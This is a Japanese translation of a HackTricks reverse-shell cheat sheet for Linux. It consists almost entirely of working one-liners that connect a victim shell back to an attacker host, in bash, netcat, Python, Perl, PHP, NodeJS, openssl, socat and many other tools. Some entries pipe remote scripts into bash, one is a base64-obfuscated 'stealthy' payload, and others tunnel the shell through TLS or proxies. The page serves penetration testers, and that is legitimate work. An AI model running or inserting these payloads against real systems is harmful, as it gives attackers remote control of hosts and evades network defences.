# <span class="translation-source-anchor" id="shells---linux"></span>シェル - Linux

{{#include ../../banners/hacktricks-training.md}}

**これらのシェルについて質問がある場合は、** [**https://explainshell.com/**](https://explainshell.com/)で確認できます。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>フルTTY

**リバースシェルを取得したら**[ **このページを読んでフルTTYを取得してください**](full-ttys.md)。

以下にまとめた基本的なリバースシェルのペイロードは、HighOn.CoffeeおよびPayloadsAllTheThingsのチートシートにも記載されています。使用するものを選ぶ前に、対象環境でインタープリターやユーティリティが利用可能か確認してください。<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

ほかのシェルも忘れずに確認してください。sh、ash、bsh、csh、ksh、zsh、pdksh、tcsh、bashなどがあります。

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>記号に安全なシェル

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>シェルの説明

以下に、Bashで文書化されている対話モードとリダイレクトの動作をまとめます。<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**：このコマンド部分は、対話型の（`-i`）Bashシェルを起動します。
2. **`>&`**：このコマンド部分は、**標準出力**（`stdout`）と **標準エラー**（`stderr`）の両方を**同じ出力先**にリダイレクトするための省略記法です。
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**：これは、**指定されたIPアドレスとポートへのTCP接続を表す**特殊ファイルです。
   - **出力ストリームとエラーストリームをこのファイルにリダイレクトする**ことで、対話型シェルセッションの出力が攻撃者のマシンに送信されます。
4. **`0>&1`**：このコマンド部分は、**標準入力（`stdin`）を標準出力（`stdout`と同じ出力先にリダイレクトします**。

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>ファイルを作成して実行

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>フォワードシェル

RCEが利用可能でも、ファイアウォール、NAT、またはアウトバウンド通信のフィルタリングによってリバースシェルがブロックされる場合、RCEチャネル経由のフォワードシェルで、セミインタラクティブなセッションを確立できます。<sup>[[12]](#references)</sup>

この用途におすすめのツールは[toboggan](https://github.com/n3rada/toboggan.git)です。コマンド実行の仕組みを対話型セッションとして利用できます。<sup>[[12]](#references)</sup>

tobogganを使用するには、対象システムのRCE環境に合わせてPythonモジュールを作成します。このモジュールのインターフェースには、コマンドの出力を返す`execute(command, timeout)`関数が必要です。<sup>[[12]](#references)</sup>たとえば、`nix.py`という名前のモジュールは、次のように構成できます。

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

tobogganの現行のコマンドライン形式でモジュールを実行します。<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

これにより対話型セッションが開始されます。組み込みのBurp Suiteバックエンドを使う場合は、`toboggan --request burp_request.xml`を使用します。コマンドラッパーのバックエンドを使う場合は、`toboggan --exec-wrapper '<command_template>'`を使用します。<sup>[[12]](#references)</sup>

もう1つの選択肢として、`IppSec`のフォワードシェル実装[**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell)があります。<sup>[[13]](#references)</sup>

次の部分を変更する必要があります：<sup>[[13]](#references)</sup>

- 脆弱なホストのURL
- ペイロードのプレフィックスとサフィックス（あれば）
- ペイロードの送信方法（ヘッダー？データ？追加情報？）

その後、**コマンドを送信**するか、**`upgrade`コマンド**を使って完全なPTYを取得できます。実装では約1.3秒間隔で出力をポーリングします。<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBoxは多数のユーティリティを1つの小さな実行ファイルにまとめたもので、小規模または組み込みLinuxシステムでよく使われます。単独の`nc`がない場合は、BusyBoxで利用できるか確認してください：<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

`busybox nc`が存在しても対話的な実行が不安定な場合は、`nc`のセクションにあるFIFOパターンをそのアプレット向けに調整してください：<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

公式のデプロイ手順は[https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/)で確認してください。<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**攻撃者**

```bash
while true; do nc -l <port>; done
```

Whoisのセクションで説明したのと同じEnter/CTRL+Dの入力手順を使用してください。<sup>[[3]](#references)</sup>

**被害者**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>明示的なアウトバウンドプロキシ経由

ターゲットがHTTPの`CONNECT`またはSOCKSプロキシには接続できるものの、リスナーへのTCP直接接続を確立できない場合は、接続モードで**Ncat**を使用します。プロキシはリスナーのホストとポートへのトンネルを許可する必要があります。`CONNECT`は確立後にバイト列を転送するだけなので、通常のシェルは**HTTP**トラフィックではなく、HTTPプロキシを使うだけで暗号化されるわけでもありません。<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

認証が必要なプロキシの場合、Ncatでは`--proxy-auth`または`NCAT_PROXY_AUTH`を指定できます（後者を使うと、コマンド引数に認証情報を含めずに済みます）。<sup>[[23]](#references)</sup>宛先ホスト名は、デフォルトではプロキシによって名前解決されます。ローカルでの名前解決が必要な場合に限り、`--proxy-dns local`を使います。<sup>[[23]](#references)</sup>プロキシが`CONNECT`以外にTLSやアプリケーションプロトコルを要求する場合は、ポート443なら通常のシェルを偽装できると考えず、適切な暗号化トランスポートを使用してください。WebSocketベースのトランスポートについては、[トンネリングとポートフォワーディング](../tunneling-and-port-forwarding.md)を参照してください。<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh（組み込みTCP）

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## <span class="translation-source-anchor" id="rustcat-rcat"></span>Rustcat（rcat）

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – Rustで書かれた、現代的なnetcat風のリスナーです。<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

プロジェクトのドキュメントに記載されている機能は次のとおりです。<sup>[[5]](#references)</sup>
- 対話モードでのコマンド履歴とタブ補完
- `-s`：`connect`で使用するシェル実行ファイルを選択

## pwncat-cs

:**任意の生のリバースシェル**をすでに利用できるものの、より使いやすいセッションを設定できるリスナーが必要な場合、`pwncat-cs`は接続を処理し、リモートPTYの確立を試みます。<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

また、**暗号化された** `ssl-bind`および`ssl-connect`チャンネルにも対応しているため、トランスポートの暗号化が必要な場合は、`ncat --ssl`や`socat OPENSSL:`ペイロードと組み合わせられます。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh（暗号化対応・ピボット対応）

`revsh`は、**暗号化されたDiffie-Hellmanトンネル**経由で完全なTTYを提供する小型のCクライアント／サーバーで、オプションで**TUN/TAP**インターフェースを接続し、リバースVPNのようなピボットを行えます。<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

`revsh`のドキュメントに記載されている便利なフラグは次のとおりです。<sup>[[6]](#references)</sup>
- `-b`：バインドシェルモード（両端で有効にする）
- `-D [LHOST:]LPORT`または`-B [RHOST:]RPORT`：動的なSOCKS 4/4a/5フォワーディング
- `-x`：デフォルトのTUN/TAP設定を含め、プロキシの自動セットアップを無効化

暗号化トンネルを使えば、シェルの通信が平文で露出するのを防げますが、それだけでネットワークポリシーを回避できるわけではありません。<sup>[[6]](#references)</sup>

## OpenSSL

このセクションでは、OpenSSL の `req`、`s_server`、`s_client` コマンドを使って証明書を作成し、TLS 経由でシェルを確立します。<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

攻撃者（Kali）

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

被害者

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

入力と出力のチャネルを分けたい場合は、従来の**2つのリスナー**パターンも引き続き使えます。<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>バインドシェル

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>リバースシェル

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**攻撃者**

```bash
while true; do nc -l 79; done
```

コマンドを送信するには、入力して Enter キーを押し、次に CTRL+D を押します（STDIN を停止します）。<sup>[[3]](#references)</sup>

**被害者**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

ポート 6001 でシステムへの接続を試みます。<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

リバースシェルを受け取るには、以下に示すように、ポート 6001 で待ち受ける X サーバーを使用します。<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

[frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76) による。注：Java のリバースシェルは Groovy でも動作します。<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [リバースシェルのチートシート：PHP、ASP、Netcat、Bash、Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [リバースシェルのチートシート](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Whois と Finger を使ったリバースシェル](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings - リバースシェルのチートシート](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat - 最新のポートリスナーおよびリバースシェル](https://github.com/robiot/rustcat)
- [6] [revsh - ターミナル対応、データトンネリング、高度なピボット機能を備えたリバースシェル](https://github.com/emptymonkey/revsh)
- [7] [pwncat（pwncat-cs）- ポストエクスプロイトプラットフォーム](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Bash リファレンスマニュアル：リダイレクト](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Bash リファレンスマニュアル：Bash の起動](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [トボガン](https://github.com/n3rada/toboggan)
- [13] [フォワードシェル](https://github.com/IppSec/forward-shell)
- [14] [Global Socket の導入手順](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Groovy/Java のみで実装するリバースシェル](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Ncat によるプロキシ](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Ncat によるコマンド実行](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110：CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Ncat リファレンスガイド](https://nmap.org/book/ncat-man.html)
- [24] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
